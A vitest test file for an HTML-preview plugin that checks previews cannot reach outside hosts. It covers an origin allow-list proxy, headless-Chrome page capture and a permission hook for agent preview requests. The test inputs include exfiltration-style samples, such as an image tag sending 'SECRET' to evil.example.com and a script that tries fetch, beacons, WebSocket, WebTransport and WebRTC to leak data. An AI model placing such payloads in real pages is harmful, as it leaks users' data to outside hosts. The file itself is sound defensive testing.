import dgram from "node:dgram";
import { once } from "node:events";
import { rm } from "node:fs/promises";
import http from "node:http";
import type { AddressInfo } from "node:net";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import contribute from "../index.server";
import { capturePage } from "../server/browser";
import { findOrigins } from "../server/markup";
import { previewDocument } from "../server/page-script";
import { PageStore } from "../server/pages";
import { onlyOrigins } from "../server/public-proxy";
import { previewInput, previewPage } from "../server/tools";
import { getPageRpc, type Preferences } from "../shared/contract";
import { CHROME, tempDir, toolDeps } from "./helpers";

const proxies = vi.hoisted(() => [] as Array<{ allow?(host: string, port: number): boolean }>);
vi.mock("../server/public-proxy", async (original) => {
  const real = await original<typeof import("../server/public-proxy")>();
  return {
    ...real,
    startPublicProxy: (network = {}) => {
      proxies.push(network);
      return real.startPublicProxy(network);
    },
  };
});

const NONE = { resourceDomains: [], connectDomains: [] };

it("lets the preview's proxy reach only the sites the page may load", () => {
  const { allow } = onlyOrigins(["https://a.example.com", "wss://b.example.com:8443", "https://*.tile.example.com"]);
  expect(allow!("a.example.com", 443)).toBe(true);
  expect(allow!("b.example.com", 8443)).toBe(true);
  expect(allow!("x.tile.example.com", 443)).toBe(true);
  for (const [host, port] of [["a.example.com", 80], ["b.example.com", 443], ["evil.com", 443], ["tile.example.com", 443], ["xtile.example.com", 443], ["127.0.0.1", 443]] as const) {
    expect(allow!(host, port), `${host}:${port}`).toBe(false);
  }
  expect(onlyOrigins([]).allow!("a.example.com", 443)).toBe(false);
});

describe.skipIf(!CHROME)("with remote content blocked (needs Chrome or Chromium)", () => {
  it("gives the tools' preview a proxy that reaches nothing", async () => {
    const dir = await tempDir();
    const { deps } = toolDeps(dir, { allowRemote: false });
    await previewPage(previewInput.parse({ html: '<img src="https://i.example.com/x.png">' }), deps);
    expect(proxies.at(-1)!.allow!("i.example.com", 443)).toBe(false);
    await rm(dir, { recursive: true, force: true });
  }, 60_000);

  it("sends nothing out of the preview, by any route", async () => {
    const asked: string[] = [];
    let packets = 0;
    let connections = 0;
    const udp = dgram.createSocket("udp4");
    udp.on("message", () => (packets += 1));
    udp.bind(0, "127.0.0.1");
    await once(udp, "listening");
    const server = http.createServer((_, response) => response.end());
    server.on("connection", () => (connections += 1));
    server.listen(0, "127.0.0.1");
    await once(server, "listening");
    const port = (server.address() as AddressInfo).port;
    const udpPort = udp.address().port;

    const urls = ["https://s.example.com/x", "http://h.example.com/x", `http://127.0.0.1:${port}/x`, "//p.example.com/x"];
    const tags = urls
      .map((u) => `<img src="${u}"><link rel=stylesheet href="${u}"><script src="${u}"></script><link rel=preconnect href="${u}"><link rel=dns-prefetch href="${u}"><link rel=prefetch href="${u}"><iframe src="${u}"></iframe>`)
      .join("");
    const script = `for(const u of ${JSON.stringify(urls)}){fetch(u).catch(()=>{});navigator.sendBeacon(u,"d");window.open(u)}
      try{new WebSocket("wss://w.example.com/x")}catch(e){}
      try{new WebTransport("https://wt.example.com:${udpPort}/x").ready.catch(()=>{})}catch(e){}
      try{new WebTransport("https://127.0.0.1:${udpPort}/x").ready.catch(()=>{})}catch(e){}
      const rtc=(w)=>{try{const c=new w.RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:${udpPort}"}]});c.createDataChannel("x");c.createOffer().then((o)=>c.setLocalDescription(o))}catch(e){}};
      rtc(window);const f=document.createElement("iframe");document.body.appendChild(f);rtc(f.contentWindow);
      setTimeout(()=>{location.href="https://n.example.com/?d=1"},100)`;
    await capturePage({
      executable: CHROME!,
      html: previewDocument(`<body>${tags}<script>${script}</script><meta http-equiv=refresh content="0;url=https://m.example.com/">`, NONE),
      width: 360,
      appearance: "light",
      network: {
        ...onlyOrigins([]),
        async resolve(host) {
          asked.push(host);
          return [];
        },
      },
    });
    await new Promise((resolve) => setTimeout(resolve, 500));
    expect({ asked, packets, connections }).toEqual({ asked: [], packets: 0, connections: 0 });
    udp.close();
    server.close();
  }, 60_000);

  it("still looks up the sites a page is allowed", async () => {
    const asked: string[] = [];
    const html = '<img src="https://ok.example.com/x"><img src="https://s.tile.example.com/y"><script>fetch("https://"+"other.example.com").catch(()=>{})</script>';
    const origins = findOrigins(html);
    await capturePage({
      executable: CHROME!,
      html: previewDocument(html, origins),
      width: 360,
      appearance: "light",
      network: {
        ...onlyOrigins(origins.connectDomains),
        async resolve(host) {
          asked.push(host);
          return [];
        },
      },
    });
    expect([...new Set(asked)].sort()).toEqual(["ok.example.com", "s.tile.example.com"]);
  }, 60_000);
});

describe("as the plugin is wired", () => {
  let dir: string;
  let settings: Partial<Preferences> = {};
  let permission: (event: object) => Promise<unknown>;
  let getPage: (input: { pageId: string }) => Promise<{ resourceDomains: string[]; connectDomains: string[] }>;
  let dispose: () => Promise<void>;
  beforeAll(async () => {
    dir = await tempDir();
    dispose = await contribute({
      dataDir: dir,
      registerSettings: () => ({ read: async () => ({ status: "ready", values: { mode: "auto", ...settings } }) }),
      addHook(name: string, hook: typeof permission) {
        if (name === "agent.permission.before") permission = hook;
      },
      handle(rpc: unknown, handler: typeof getPage) {
        if (rpc === getPageRpc) getPage = handler;
      },
    } as never);
  });
  afterAll(async () => {
    await dispose();
    await rm(dir, { recursive: true, force: true });
  });

  const ask = (html: string) =>
    permission({
      agent: { cwd: dir },
      request: { name: "mcp__paseo_html__html_preview", input: { html } },
    });

  it("asks before a page that names another site, only while remote content is on", async () => {
    settings = { allowRemote: true };
    expect(await ask("<p>x</p>")).toEqual({ type: "allow" });
    for (const html of [
      '<img src="https://evil.example.com/?d=SECRET">',
      '<script>fetch("https://cdn.jsdelivr.net/x")</script>',
      '<link href="https://fonts.googleapis.com/css2?family=Inter">',
      '<script>new WebSocket("wss://w.example.com")</script>',
    ]) {
      expect(await ask(html), html).toBeUndefined();
    }
    settings = { allowRemote: false };
    expect(await ask('<img src="https://evil.example.com/?d=SECRET">')).toEqual({ type: "allow" });
  });

  it("gives a shown page no remote sites while they are blocked", async () => {
    const pageId = await new PageStore(path.join(dir, "pages")).save({
      html: "",
      resourceDomains: ["https://a.example.com"],
      connectDomains: ["https://a.example.com"],
    });
    settings = { allowRemote: false };
    expect(await getPage({ pageId })).toMatchObject({ resourceDomains: [], connectDomains: [] });
  });
});
